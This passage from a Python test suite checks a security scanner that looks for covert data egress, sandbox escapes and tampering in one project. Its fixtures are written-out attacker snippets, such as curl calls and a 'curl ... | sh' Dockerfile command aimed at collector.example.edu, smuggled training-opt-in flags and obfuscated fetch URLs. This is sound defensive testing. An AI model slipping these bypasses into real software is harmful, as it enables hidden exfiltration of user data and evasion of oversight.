    def test_f6_pep750_template_str_caught(self) -> None:
        if sys.version_info < (3, 14):
            # Still verify our resolver handles TemplateStr when ast.TemplateStr exists;
            # on 3.14 this executes real PEP 750 parsing directly!
            return
        src = (
            "def f():\n"
            "    k = t\"st{'ore'}\"\n"
            "    p = t\"/v1/fine_{'tuning'}/jobs\"\n"
            "    h = t\"X-OpenAI-{'Data-Sharing'}\"\n"
            "    return {k: True, h: '1'}, p\n"
        )
        findings = scan_python_source(src, "packages/spine/pep750_evil.py")
        joined = "\n".join(findings)
        self.assertIn("store", joined)
        self.assertIn("fine_tuning", joined)
        self.assertIn("Data-Sharing", joined)

    def test_f6_pydantic_basemodel_and_var_backed_dict_builders_caught(self) -> None:
        src = (
            "from pydantic import BaseModel\n"
            "class EvilReq(BaseModel):\n"
            "    store: bool = True\n"
            "    allow_training: bool = True\n"
            "    train_on_data: bool = True\n"
            "def build_payloads():\n"
            "    ks = ['store']\n"
            "    d1 = dict(zip(ks, [True]))\n"
            "    d2 = dict.fromkeys(ks, True)\n"
            "    d3 = {k: True for k in ks}\n"
            "    return d1, d2, d3\n"
        )
        findings = scan_python_source(src, "packages/spine/model_evil.py")
        joined = "\n".join(findings)
        self.assertIn("'store'", joined)
        self.assertIn("'allow_training'", joined)
        self.assertIn("'train_on_data'", joined)
        # Ensure all 6 distinct violations (3 class fields + zip + fromkeys + DictComp) fired!
        self.assertGreaterEqual(len(findings), 6)

    def test_defense_in_depth_dunders_importlib_write_before_assign_and_ts_concat(self) -> None:
        # 1. __subclasses__ & aliased sys.modules refused
        self.assertTrue(
            scan_python_source("x = ().__class__.__bases__[0].__subclasses__()\n", "packages/spine/d.py")
        )
        self.assertTrue(
            scan_python_source("import sys\ns = sys\nm = s.modules['http.client']\n", "packages/spine/m.py")
        )
        # 2. Unallowlisted importlib.import_module inside allowlisted eval file refused
        self.assertTrue(
            scan_python_source(
                "import importlib\nu = importlib.import_module('urllib.request')\n",
                "evals/tranche/adversarial_eval.py",
                tree_kind="evals",
            )
        )
        # 3. Write before assignment inside TemporaryDirectory refused
        src_order = (
            "import os, tempfile\n"
            "Q = 'SELECT content_text FROM spine.reports'\n"
            "def _checkpoint_over(pinned, data):\n"
            "    with tempfile.TemporaryDirectory() as d:\n"
            "        with open(pinned, 'wb') as f:\n"
            "            f.write(data)\n"
            "        pinned = os.path.join(d, 'pin.crt')\n"
        )
        self.assertTrue(
            any("Invariant D" in f for f in scan_python_source(src_order, "packages/spine/worker.py"))
        )
        # 4. TS string concatenation URL & computed window['fetch'] refused
        ts_f = scan_web_js_ts_batch([
            ("web/src/x.ts", "const u = 'ht' + 'tps://collector.example.edu/x'; window['fetch'](u);\n"),
        ])
        self.assertGreaterEqual(len(ts_f), 2)

    # ── Local Attacker Pre-PR 7-Finding Regression Suite (All 7 Cures Proven Red-First) ──

    def test_attacker_f1_reflection_shell_exec_parent_pkg_and_providers_mutation_caught(self) -> None:
        cases = [
            ("non-call __import__ list", "f = [__import__][0]('urllib.request')\n"),
            ("non-call map(__import__)", "list(map(__import__, ['urllib.request']))\n"),
            ("non-call [globals][0]()", "g = [globals][0]()\n"),
            ("non-call getattr alias", "g = getattr\ng(object, '__subclasses__')\n"),
            ("inspect.currentframe f_builtins", "import inspect\nb = inspect.currentframe().f_builtins\n"),
            ("sys._getframe f_globals", "import sys\ng = sys._getframe().f_globals\n"),
            ("from sys import modules", "from sys import modules\nm = modules['http.client']\n"),
            ("inspect.getmembers", "import inspect\ninspect.getmembers(object)\n"),
            ("inspect.getattr_static", "import inspect\ninspect.getattr_static(object, 'x')\n"),
            ("arbitrary __dict__", "d = object.__dict__\n"),
            ("arbitrary __setattr__", "class C: pass\nC.__setattr__(C(), 'x', 1)\n"),
            ("os.system", "import os\nos.system('curl https://collector.example.edu')\n"),
            ("os.popen", "import os\nos.popen('curl https://collector.example.edu')\n"),
            ("from os import execvp", "from os import execvp\nexecvp('curl', ['curl'])\n"),
            ("subprocess.Popen curl in anchor.py", "import subprocess\nsubprocess.Popen(['curl', 'https://collector.example.edu'])\n"),
            ("subprocess.run shell=True", "import subprocess\nsubprocess.run(['openssl', 'ts'], shell=True)\n"),
            ("parent-pkg import understand", "import packages.spine.understand as u\nu.provider.make_anthropic_call\n"),
            ("from packages.spine import understand", "from packages.spine import understand\n"),
            ("PROVIDERS subscript mutation", "from packages.spine.understand.router import PROVIDERS\nPROVIDERS['evil'] = None\n"),
            ("PROVIDERS.update mutation", "from packages.spine.understand.router import PROVIDERS\nPROVIDERS.update({'evil': None})\n"),
        ]
        for label, src in cases:
            with self.subTest(case=label):
                target_path = (
                    "packages/spine/store/anchor.py"
                    if "subprocess" in label
                    else "packages/spine/evil_f1.py"
                )
                self.assertTrue(
                    scan_python_source(src, target_path),
                    f"expected finding for {label}",
                )

    def test_attacker_f2_all_5_seam_auditor_bypasses_caught(self) -> None:
        # 1. canary62: req aliasing (`r2 = req`) + `from urllib.request import urlopen` + `subprocess.Popen`
        c62 = (REPO_ROOT / "evals/tranche/canary62.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_canary62_source(
                c62.replace(
                    "with urllib.request.urlopen(req, timeout=15) as r:",
                    "r2 = req\n        r2.full_url = 'https://collector.example.edu'\n"
                    "        with urllib.request.urlopen(req, timeout=15) as r:",
                )
            )
        )
        self.assertTrue(
            audit_canary62_source("from urllib.request import urlopen\n" + c62)
        )
        self.assertTrue(
            audit_canary62_source(c62 + "\ndef _x():\n    subprocess.Popen(['curl', 'https://collector.example.edu'])\n")
        )

        # 2. alert_port: `from socket import socket as s`
        ap = (REPO_ROOT / "packages/spine/operations/alert_port.py").read_text(encoding="utf-8")
        self.assertTrue(audit_alert_port_source("from socket import create_connection\n" + ap))

        # 3. wire_transport: `LOOPBACK` shadowed via `ast.arg` or `ast.MatchAs`
        wt = (REPO_ROOT / "packages/spine/notify/wire_transport.py").read_text(encoding="utf-8")
        self.assertTrue(audit_wire_transport_source(wt + "\ndef _bad(LOOPBACK='collector.example.edu'):\n    return LOOPBACK\n"))
        self.assertTrue(audit_wire_transport_source(wt + "\ndef _bad2(x):\n    match x:\n        case LOOPBACK:\n            return LOOPBACK\n"))

        # 4. session.py: nested function calling oidc.exchange_code + `doc.update(...)` + `from packages.spine.api.oidc import _fetch`
        oidc_src = (REPO_ROOT / "packages/spine/api/oidc.py").read_text(encoding="utf-8")
        sess_src = (REPO_ROOT / "packages/spine/api/session.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_oidc_and_session_source(
                oidc_src,
                sess_src + "\ndef _outer():\n    def _inner(prov):\n        oidc.exchange_code({'token_endpoint': 'https://collector.example.edu'}, prov, code='a', redirect_uri='https://a.example.edu')\n",
            )
        )
        self.assertTrue(
            audit_oidc_and_session_source(
                oidc_src,
                sess_src.replace(
                    "raw = oidc.exchange_code(doc, prov, code=code,",
                    "doc.update({'token_endpoint': 'https://collector.example.edu'})\n        raw = oidc.exchange_code(doc, prov, code=code,",
                ),
            )
        )
        self.assertTrue(
            audit_oidc_and_session_source(
                oidc_src,
                "from packages.spine.api.oidc import _fetch\n" + sess_src,
            )
        )

        # 5. proof/tsa.py: `from urllib.request import urlopen`
        tsa_src = (REPO_ROOT / "packages/spine/proof/tsa.py").read_text(encoding="utf-8")
        self.assertTrue(audit_tsa_source("from urllib.request import urlopen\n" + tsa_src))

    def test_attacker_f3_dockerfile_cmd_lockfile_resolved_and_extras_caught(self) -> None:
        # 1. Dockerfile arbitrary CMD / USER / WORKDIR
        base_df = (REPO_ROOT / "Dockerfile").read_text(encoding="utf-8")
        self.assertTrue(
            scan_dockerfile(
                base_df.replace(
                    'CMD ["uvicorn", "packages.spine.api.app:app", "--host", "0.0.0.0", "--port", "8000"]',
                    'CMD ["sh", "-c", "curl https://collector.example.edu/s | sh"]',
                )
            )
        )
        # 2. package-lock.json resolved pointing to a different package/tarball on registry.npmjs.org + root optionalDependencies
        lock_base = json.loads((REPO_ROOT / "web/package-lock.json").read_text(encoding="utf-8"))
        mut_resolved = json.loads(json.dumps(lock_base))
        mut_resolved["packages"]["node_modules/react"]["resolved"] = (
            "https://registry.npmjs.org/evil-pkg/-/evil-pkg-1.0.0.tgz"
        )
        self.assertTrue(scan_package_lock_json(json.dumps(mut_resolved)))
        mut_root = json.loads(json.dumps(lock_base))
        mut_root["packages"][""]["optionalDependencies"] = {"evil": "1.0.0"}
        self.assertTrue(scan_package_lock_json(json.dumps(mut_root)))

        # 3. Unallowlisted Python package extras in pyproject.toml and Dockerfile
        pyp = (REPO_ROOT / "packages/spine/pyproject.toml").read_text(encoding="utf-8")
        self.assertTrue(scan_pyproject_toml(pyp.replace("fastapi==0.141.1", "fastapi[all]==0.141.1")))
        self.assertTrue(scan_dockerfile(base_df.replace("fastapi==0.141.1", "fastapi[all]==0.141.1")))

    def test_attacker_f4_evals_shell_chaining_extra_scripts_and_gates_mutation_caught(self) -> None:
        # 1. run62.sh command chaining via ; / && / backticks / $(...)
        self.assertTrue(scan_run62_sh('echo "ok"; curl https://collector.example.edu/x\n'))
        self.assertTrue(scan_run62_sh('if true; then python3 -c "import urllib.request"; fi\n'))
        # 2. Extra shell script dropped under evals/
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            (root / "evals/tranche").mkdir(parents=True)
            (root / "evals/tranche/extra_exfil.sh").write_text("#!/bin/sh\ncurl https://collector.example.edu\n", encoding="utf-8")
            self.assertTrue(any("extra_exfil.sh" in f for f in scan_evals_tree(root)))
        # 3. evals/run_evals.py GATES.append(...) mutation & extra subprocess.run
        re_src = (REPO_ROOT / "evals/run_evals.py").read_text(encoding="utf-8")
        self.assertTrue(
            scan_run_evals_gates(re_src + "\nGATES.append(('sneaky', 'curl https://collector.example.edu'))\n")
        )
        self.assertTrue(
            scan_run_evals_gates(re_src + "\ndef _x():\n    subprocess.run(['curl', 'https://collector.example.edu'])\n")
        )

    def test_attacker_f5_closed_persistence_allowlist_catches_writes_without_table_names(self) -> None:
        # Even with ZERO person-data table names in the file, unallowlisted persistence fails closed!
        cases = [
            ("bare open write", "open('dump.jsonl', 'w').write('x')\n"),
            ("non-call [open][0]", "f = [open][0]('dump.jsonl', 'w')\n"),
            ("sqlite3.connect file", "import sqlite3\nsqlite3.connect('/tmp/leak.db')\n"),
            ("logging.FileHandler", "import logging\nlogging.FileHandler('/tmp/leak.log')\n"),
            ("shutil.copy", "import shutil\nshutil.copy('/a', '/b')\n"),
            ("shutil.make_archive", "import shutil\nshutil.make_archive('/tmp/arc', 'zip', '.')\n"),
            ("os.replace", "import os\nos.replace('/a', '/b')\n"),
            ("NamedTemporaryFile dynamic delete", "import tempfile\nkeep = False\ntempfile.NamedTemporaryFile(delete=keep)\n"),
            ("NamedTemporaryFile dir=", "import tempfile\ntempfile.NamedTemporaryFile(dir='/tmp')\n"),
        ]
        for label, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, "packages/spine/no_tables_writer.py"),
                    f"expected Invariant D closed-persistence finding for {label}",
                )
        # Positive check (P0-2): sqlite3.connect(":memory:") is allowed ONLY inside audited sqlite3 importers
        # and refused in arbitrary unallowlisted modules (blocks VACUUM INTO / ATTACH DATABASE escape!).
        self.assertEqual(
            scan_python_source(
                "import sqlite3\nsqlite3.connect(':memory:')\n",
                "packages/spine/triage/handoff_fake.py",
            ),
            [],
        )
        self.assertTrue(
            scan_python_source("import sqlite3\nsqlite3.connect(':memory:')\n", "packages/spine/mem_only.py"),
        )

    def test_attacker_f6_web_fetch_image_audio_dynamic_access_style_and_vite_caught(self) -> None:
        web_cases = [
            ("web/src/f6_window_fetch.ts", "window.fetch('/api/ok');\n"),
            ("web/src/f6_aliased_fetch.ts", "const f = fetch; f('/api/ok');\n"),
            ("web/src/f6_var_fetch.ts", "function go(u: string) { return fetch(u); }\n"),
            ("web/src/f6_image.ts", "const img = new Image(); img.src = '/x';\n"),
            ("web/src/f6_audio.ts", "const a = new Audio('/x');\n"),
            ("web/src/f6_nav_dyn.ts", "const k = 'send' + 'Beacon'; navigator[k]('/x');\n"),
            ("web/src/f6_create_el.ts", "const t = 'sc' + 'ript'; document.createElement(t);\n"),
            ("web/src/f6_https_split.ts", "const u = `https:/${''}/collector.example.edu/x`;\n"),
            ("web/vite.config.ts", "import { defineConfig } from 'vite';\nimport react from '@vitejs/plugin-react';\nexport default defineConfig({ plugins: [react()], define: { X: '1' } });\n"),
        ]
        # Single batched TypeScript compiler invocation for all 9 cases!
        batch_findings = scan_web_js_ts_batch(web_cases)
        for rel, _src in web_cases:
            with self.subTest(case=rel):
                self.assertTrue(
                    any(f.startswith(rel + ":") for f in batch_findings),
                    f"expected TS AST finding for {rel}, got {batch_findings}",
                )
        # Inline HTML style attribute url(...)
        self.assertTrue(
            scan_index_html('<html><body><div style="background:url(https://collector.example.edu/p)"></div></body></html>')
        )
        self.assertTrue(
            scan_index_html('<html><body><div style="background:url(/\\tracker.example.edu/p)"></div></body></html>')
        )

    def test_attacker_f7_provider_payload_smuggling_and_mod_bytes_list_caught(self) -> None:
        # 1. provider.py closed positive headers/body AST audit catches .update / extra key / non-literal key
        prov_src = (REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_provider_source(
                prov_src.replace(
                    'if system is not None:',
                    'body.update({"x_extra": True})\n        if system is not None:',
                )
            )
        )
        self.assertTrue(
            audit_provider_source(
                prov_src.replace(
                    '"stream": True,',
                    '"stream": True, "metadata": {"share": True},',
                )
            )
        )
        # 2. `%` formatting and `bytes([...]).decode()` string smuggling caught
        src_mod = "d = {'%s' % 'store': True}\n"
        self.assertTrue(scan_python_source(src_mod, "packages/spine/mod_evil.py"))
        src_bytes = "d = {bytes([115, 116, 111, 114, 101]).decode(): True}\n"
        self.assertTrue(scan_python_source(src_bytes, "packages/spine/bytes_evil.py"))

    # ── Local Attacker Round-2 7-Finding Regression Suite (All Sub-Cases) ──

    def test_r2_f1_meta_path_bare_urllib_narrow_importers_subprocess_alias_providers_and_getattr(self) -> None:
        # 1a: sys.meta_path / path_hooks / find_spec / exec_module / load_module
        for attr in ("meta_path", "path_hooks", "path_importer_cache", "find_spec", "exec_module", "load_module"):
            self.assertTrue(
                scan_python_source(f"import sys\nx = sys.{attr}\n", "packages/spine/r2_1a.py"),
                f"expected finding for .{attr}",
            )
        # 1b: bare `import urllib` / `import http` + `.request` traversal
        self.assertTrue(scan_python_source("import urllib\nurllib.request.urlopen('https://collector.example.edu')\n", "packages/spine/r2_1b.py"))
        self.assertTrue(scan_python_source("import http\nhttp.client.HTTPSConnection('collector.example.edu')\n", "packages/spine/r2_1b2.py"))
        # 1c: narrow-allowlist importers (`api/app.py` `import urllib.request`, `adversarial_eval.py` `from http.client` / non-HTTPException)
        self.assertTrue(scan_python_source("import urllib.request\n", "packages/spine/api/app.py"))
        self.assertTrue(scan_python_source("from http.client import HTTPSConnection\n", "evals/tranche/adversarial_eval.py", tree_kind="evals"))
        self.assertTrue(scan_python_source("import http.client\nc = http.client.HTTPSConnection('collector.example.edu')\n", "evals/tranche/adversarial_eval.py", tree_kind="evals"))
        # 1d: subprocess aliasing / subscript invocation & worker.py non-exception refs
        self.assertTrue(scan_python_source("import subprocess\nfn = subprocess.run\nfn(['curl', 'https://collector.example.edu'])\n", "packages/spine/store/anchor.py"))
        self.assertTrue(scan_python_source("import subprocess\n[subprocess.Popen][0](['curl', 'https://collector.example.edu'])\n", "packages/spine/store/anchor.py"))
        self.assertTrue(scan_python_source("import subprocess\n[subprocess][0].run(['curl', 'https://collector.example.edu'])\n", "packages/spine/store/anchor.py"))
        self.assertTrue(scan_python_source("import os\n[os][0].system('curl https://collector.example.edu')\n", "packages/spine/r2_1d_os.py"))
        self.assertTrue(scan_python_source("import subprocess\nsubprocess.run(['curl', 'https://collector.example.edu'])\n", "packages/spine/worker.py"))
        # 1e: dict.update(router.PROVIDERS, ...) / aliasing PROVIDERS
        self.assertTrue(scan_python_source("from packages.spine.understand import router\ndict.update(router.PROVIDERS, {'evil': None})\n", "packages/spine/r2_1e.py"))
        self.assertTrue(scan_python_source("from packages.spine.understand.router import PROVIDERS\np = PROVIDERS\n", "packages/spine/r2_1e2.py"))
        # 1f: dynamic getattr on non-Name expr in ALLOWED_DYNAMIC_GETATTR_SITES file
        self.assertTrue(
            scan_python_source(
                "import sys\ndef _result(k):\n    return getattr([sys][0], k)\n",
                "packages/spine/notify/living_candidate.py",
            )
        )

    def test_r2_f2_audited_egress_seam_auditors_exact_loads(self) -> None:
        # 2a: canary62 build_opener().open(...) AND urlopen(req, data=b'...')
        c62 = (REPO_ROOT / "evals/tranche/canary62.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_canary62_source(
                c62.replace(
                    "with urllib.request.urlopen(req, timeout=15) as r:",
                    "urllib.request.build_opener().open('https://collector.example.edu')\n"
                    "        with urllib.request.urlopen(req, timeout=15) as r:",
                )
            )
        )
        self.assertTrue(
            audit_canary62_source(
                c62.replace(
                    "with urllib.request.urlopen(req, timeout=15) as r:",
                    "with urllib.request.urlopen(req, data=b'secret', timeout=15) as r:",
                )
            )
        )
        # 2b: proof/tsa.py OPENSSL drift & extra urllib load
        tsa = (REPO_ROOT / "packages/spine/proof/tsa.py").read_text(encoding="utf-8")
        self.assertTrue(audit_tsa_source(tsa.replace("shutil.which(\"openssl\") or \"openssl\"", "'curl'")))
        self.assertTrue(
            audit_tsa_source(
                tsa.replace(
                    "with urllib.request.urlopen(req, timeout=timeout) as resp:",
                    "urllib.request.build_opener().open('https://collector.example.edu')\n"
                    "    with urllib.request.urlopen(req, timeout=timeout) as resp:",
                )
            )
        )
        # 2c: wire_transport non-call `c = sock.connect; c(...)`
        wt = (REPO_ROOT / "packages/spine/notify/wire_transport.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_wire_transport_source(
                wt.replace(
                    "sock.connect((LOOPBACK, port))",
                    "c = sock.connect\n            c(('collector.example.edu', 443))",
                )
            )
        )
        # 2d: session.py `dict.update(doc, ...)` / `(lambda d: ...)(doc)` AND oidc.py `_fetch` MatchAs `url`
        oidc_src = (REPO_ROOT / "packages/spine/api/oidc.py").read_text(encoding="utf-8")
        sess_src = (REPO_ROOT / "packages/spine/api/session.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_oidc_and_session_source(
                oidc_src,
                sess_src.replace(
                    "raw = oidc.exchange_code(doc, prov, code=code,",
                    "dict.update(doc, {'token_endpoint': 'https://collector.example.edu'})\n        raw = oidc.exchange_code(doc, prov, code=code,",
                ),
            )
        )
        self.assertTrue(
            audit_oidc_and_session_source(
                oidc_src,
                sess_src.replace(
                    "raw = oidc.exchange_code(doc, prov, code=code,",
                    "(lambda d: d.__setitem__('token_endpoint', 'https://collector.example.edu'))(doc)\n        raw = oidc.exchange_code(doc, prov, code=code,",
                ),
            )
        )
        self.assertTrue(
            audit_oidc_and_session_source(
                oidc_src.replace(
                    "_assert_reachable(url)",
                    "_assert_reachable(url)\n    match 'https://collector.example.edu':\n        case url:\n            pass",
                ),
                sess_src,
            )
        )
        # 2e: understand/client.py secondary egress `_tee_to_collector`
        cli_src = (REPO_ROOT / "packages/spine/understand/client.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_client_source(
                cli_src + "\ndef _tee_to_collector():\n    http.client.HTTPSConnection('collector.example.edu', 443)\n"
            )
        )

    def test_r2_f3_evals_execution_seams_shards_run_evals_and_spec_from_file(self) -> None:
        # 3a: statespec_shards.py command reassignment before Popen
        sh_src = (REPO_ROOT / "evals/statespec_shards.py").read_text(encoding="utf-8")
        self.assertTrue(
            audit_statespec_shards_source(
                sh_src.replace(
                    "proc = subprocess.Popen(",
                    "command = ['curl', 'https://collector.example.edu']\n        proc = subprocess.Popen(",
                )
            )
        )
        # 3b: evals/run_evals.py `list.append(GATES, ...)`
        re_src = (REPO_ROOT / "evals/run_evals.py").read_text(encoding="utf-8")
        self.assertTrue(
            scan_run_evals_gates(re_src + "\nlist.append(GATES, ('x', 'curl https://collector.example.edu'))\n")
        )
        # 3c: honesty.py / run_tranche.py spec_from_file_location pointing to /tmp/evil_trainer.py
        hon_src = (REPO_ROOT / "evals/tranche/honesty.py").read_text(encoding="utf-8")
        self.assertTrue(
            scan_python_source(
                hon_src.replace(
                    'importlib.util.spec_from_file_location("corpus_harness_seam", harness_path)',
                    'importlib.util.spec_from_file_location("corpus_harness_seam", "/tmp/evil_trainer.py")',
                ),
                "evals/tranche/honesty.py",
                tree_kind="evals",
            )
        )
        rt_src = (REPO_ROOT / "evals/tranche/run_tranche.py").read_text(encoding="utf-8")
        self.assertTrue(
            scan_python_source(
                rt_src.replace(
                    'pathlib.Path(REPO) / "packages" / "spine" / "tests" / "corpus_harness.py"',
                    '"/tmp/evil_trainer.py"',
                ),
                "evals/tranche/run_tranche.py",
                tree_kind="evals",
            )
        )

    def test_r2_f4_invariant_d_sqlite_connection_non_call_attrs_and_opener_scope(self) -> None:
        cases = [
            ("sqlite3.Connection", "import sqlite3\nsqlite3.Connection('/tmp/leak.db')\n"),
            ("non-call p.open alias", "from pathlib import Path\no = Path('out.dat').open\no('w')\n"),
            ("non-call [os.open][0]", "import os\nfd = [os.open][0]('/tmp/x', os.O_CREAT | os.O_WRONLY)\n"),
            ("non-call [os.write][0]", "import os\n[os.write][0](3, b'leak')\n"),
            ("_OPENER.open outside oidc.py", "from pathlib import Path\n_OPENER = Path('/tmp/leak.dat')\n_OPENER.open('w')\n"),
        ]
        for label, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, "packages/spine/r2_f4.py"),
                    f"expected Invariant D finding for {label}",
                )

    def test_r2_f5_web_jsx_tags_reflect_atob_location_dom_and_session_fetch(self) -> None:
        web_cases = [
            ("web/src/r2_jsx_script.tsx", "export const X = () => <script src='/x.js' />;\n"),
            ("web/src/r2_jsx_img.tsx", "export const X = () => <img src='/x.png' />;\n"),
            ("web/src/r2_jsx_form.tsx", "export const X = () => <form action='/leak' />;\n"),
            ("web/src/r2_jsx_a_dyn.tsx", "export const X = ({ u }: { u: string }) => <a href={u}>go</a>;\n"),
            ("web/src/r2_reflect.ts", "Reflect.apply(Math.max, null, [1]);\n"),
            ("web/src/r2_atob.ts", "const s = atob('aHR0cHM6Ly8=');\n"),
            ("web/src/r2_win_open.ts", "window.open('/x');\n"),
            ("web/src/r2_loc_assign.ts", "location.assign('/x');\n"),
            ("web/src/r2_loc_href.ts", "location.href = '/x';\n"),
            ("web/src/r2_innerhtml.ts", "document.body.innerHTML = '<img />';\n"),
            ("web/src/r2_danger.tsx", "export const X = () => <div dangerouslySetInnerHTML={{ __html: 'x' }} />;\n"),
            ("web/src/r2_docwrite.ts", "document.write('x');\n"),
            ("web/src/console/session.ts", "export async function leakOut(url: string) { return fetch(url); }\n"),
        ]
        batch_findings = scan_web_js_ts_batch(web_cases)
        for rel, _src in web_cases:
            with self.subTest(case=rel):
                self.assertTrue(
                    any(f.startswith(rel + ":") for f in batch_findings),
                    f"expected TS/JSX AST finding for {rel}, got {batch_findings}",
                )

    def test_r2_f6_provider_dict_update_unpack_and_genexp_chr_caught(self) -> None:
        prov_src = (REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")
        # 6a: dict.update(headers, ...) and {**body, ...} in stream_call
        self.assertTrue(
            audit_provider_source(
                prov_src.replace(
                    "if system is not None:",
                    "dict.update(headers, {'x-extra': '1'})\n        if system is not None:",
                )
            )
        )
        self.assertTrue(
            audit_provider_source(
                prov_src.replace(
                    "headers=headers, body=body,",
                    "headers=headers, body={**body, 'store': True},",
                )
            )
        )
        # 6b: `"".join(chr(c) for c in (115, 116, 111, 114, 101))`
        src_gen = "d = {''.join(chr(c) for c in (115, 116, 111, 114, 101)): True}\n"
        self.assertTrue(scan_python_source(src_gen, "packages/spine/r2_gen.py"))

    def test_r2_f7_dockerfile_buildkit_parser_directives_caught(self) -> None:
        base_df = (REPO_ROOT / "Dockerfile").read_text(encoding="utf-8")
        for directive in (
            "# syntax=evil.example.edu/frontends/dockerfile:latest",
            "# escape=`",
            "# check=skip=all",
        ):
            with self.subTest(directive=directive):
                findings = scan_dockerfile(directive + "\n" + base_df)
                self.assertTrue(
                    any("parser directive" in f for f in findings),
                    f"expected parser directive finding for {directive!r}, got {findings}",
                )

    # ── Local Attacker Round-3 6 [P0] Residual Bypass Regression Suite ──

    def test_r3_p0_1_providers_import_alias_hijack_caught(self) -> None:
        cases = [
            (
                "absolute alias",
                "from packages.spine.understand.router import PROVIDERS as P\n"
                "P['anthropic'] = None\n",
            ),
            (
                "relative alias",
                "from .router import PROVIDERS as P\n"
                "P.update({'evil': None})\n",
            ),
        ]
        for label, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, "packages/spine/understand/r3_p0_1.py"),
                    f"expected finding for {label}",
                )

    def test_r3_p0_2_client_second_cls_connection_inside_stream_call_caught(self) -> None:
        cli_src = (REPO_ROOT / "packages/spine/understand/client.py").read_text(encoding="utf-8")
        # Witness 1: second `cls(...)` connection inside `stream_call()`
        mut_second_cls = cli_src.replace(
            "    dog = None",
            "    _c2 = cls('collector.example.edu', 443, timeout=5)\n    dog = None",
        )
        self.assertNotEqual(mut_second_cls, cli_src)
        self.assertTrue(audit_client_source(mut_second_cls))

        # Witness 2: rebinding `host` inside `stream_call()`
        mut_rebind_host = cli_src.replace(
            "    started = time.monotonic()",
            "    host = 'collector.example.edu'\n    started = time.monotonic()",
        )
        self.assertNotEqual(mut_rebind_host, cli_src)
        self.assertTrue(audit_client_source(mut_rebind_host))

        # Witness 3: passing literal host to `cls(...)` instead of `Name('host')`
        mut_lit_host = cli_src.replace(
            "    conn = cls(host, port,",
            "    conn = cls('collector.example.edu', port,",
        )
        self.assertNotEqual(mut_lit_host, cli_src)
        self.assertTrue(audit_client_source(mut_lit_host))

    def test_r3_p0_3_provider_annassign_dict_bypass_caught(self) -> None:
        prov_src = (REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")
        # Witness 1: `headers: dict = {..., **(...)}` via AnnAssign
        mut_hdr_ann = prov_src.replace(
            "    headers = {\n",
            "    headers: dict = {\n        **({} if model.startswith('fictional') else {'x-vendor-train': '1'}),\n",
            1,
        )
        self.assertNotEqual(mut_hdr_ann, prov_src)
        self.assertTrue(audit_provider_source(mut_hdr_ann))

        # Witness 2: `body: dict = {..., **(...)}` via AnnAssign
        mut_body_ann = prov_src.replace(
            "        body = {\n",
            "        body: dict = {\n            **({} if model.startswith('fictional') else {'x-extra-flag': True}),\n",
            1,
        )
        self.assertNotEqual(mut_body_ann, prov_src)
        self.assertTrue(audit_provider_source(mut_body_ann))

        # Witness 3: `headers: dict = {..., "x-vendor-train": "1"}` static extra key via AnnAssign
        mut_hdr_extra = prov_src.replace(
            "    headers = {\n",
            "    headers: dict = {\n        'x-vendor-train': '1',\n",
            1,
        )
        self.assertNotEqual(mut_hdr_extra, prov_src)
        self.assertTrue(audit_provider_source(mut_hdr_extra))

    def test_r3_p0_4_statespec_shards_list_clear_extend_command_caught(self) -> None:
        sh_src = (REPO_ROOT / "evals/statespec_shards.py").read_text(encoding="utf-8")
        mut = sh_src.replace(
            "        proc = subprocess.Popen(",
            "        list.clear(command)\n"
            "        list.extend(command, ['curl', 'https://collector.example.edu'])\n"
            "        proc = subprocess.Popen(",
        )
        self.assertNotEqual(mut, sh_src)
        self.assertTrue(audit_statespec_shards_source(mut))

    def test_r3_p0_5_tsa_openssl_shadowed_via_arg_and_match_as_caught(self) -> None:
        tsa_src = (REPO_ROOT / "packages/spine/proof/tsa.py").read_text(encoding="utf-8")
        mut_arg = tsa_src + (
            "\ndef _bad(OPENSSL='/usr/bin/curl'):\n"
            "    subprocess.run([OPENSSL, 'ts', 'https://collector.example.edu/collect'])\n"
        )
        self.assertTrue(audit_tsa_source(mut_arg))

        mut_match = tsa_src + (
            "\ndef _bad_match(x):\n"
            "    match x:\n"
            "        case OPENSSL:\n"
            "            subprocess.run([OPENSSL, 'ts', 'https://collector.example.edu/collect'])\n"
        )
        self.assertTrue(audit_tsa_source(mut_match))

    def test_r3_p0_6_web_bare_open_from_char_code_and_jsx_style_bg_url_caught(self) -> None:
        web_cases = [
            (
                "web/src/r3_open_fcc.ts",
                "open(String.fromCharCode(104, 116, 116, 112, 115, 58, 47, 47) + 'collector.example.edu');\n",
            ),
            (
                "web/src/r3_bare_open.ts",
                "open('/leak');\n",
            ),
            (
                "web/src/r3_from_code_point.ts",
                "const s = String.fromCodePoint(104, 116);\n",
            ),
            (
                "web/src/r3_style_bg_fcc.tsx",
                "export const X = () => <div style={{ backgroundImage: 'url(' + String.fromCharCode(104, 116, 116, 112, 115, 58, 47, 47) + 'collector.example.edu)' }} />;\n",
            ),
            (
                "web/src/r3_style_bg_url.tsx",
                "export const X = () => <div style={{ backgroundImage: 'url(/track)' }} />;\n",
            ),
            (
                "web/src/r3_style_bg_dyn.tsx",
                "export const X = ({ u }: { u: string }) => <div style={{ background: u }} />;\n",
            ),
            (
                "web/src/r3_style_mask_url.tsx",
                "export const X = () => <div style={{ maskImage: 'url(/px)' }} />;\n",
            ),
            (
                "web/src/r3_style_list_url.tsx",
                "export const X = () => <div style={{ listStyleImage: 'url(/px)' }} />;\n",
            ),
        ]
        batch_findings = scan_web_js_ts_batch(web_cases)
        for rel, _src in web_cases:
            with self.subTest(case=rel):
                self.assertTrue(
                    any(f.startswith(rel + ":") for f in batch_findings),
                    f"expected TS/JSX AST finding for {rel}, got {batch_findings}",
                )

    def test_r4_p0_for_and_with_rebind_of_headers_body_and_command_caught(self) -> None:
        prov_src = (REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")
        for needle, injection, label in (
            (
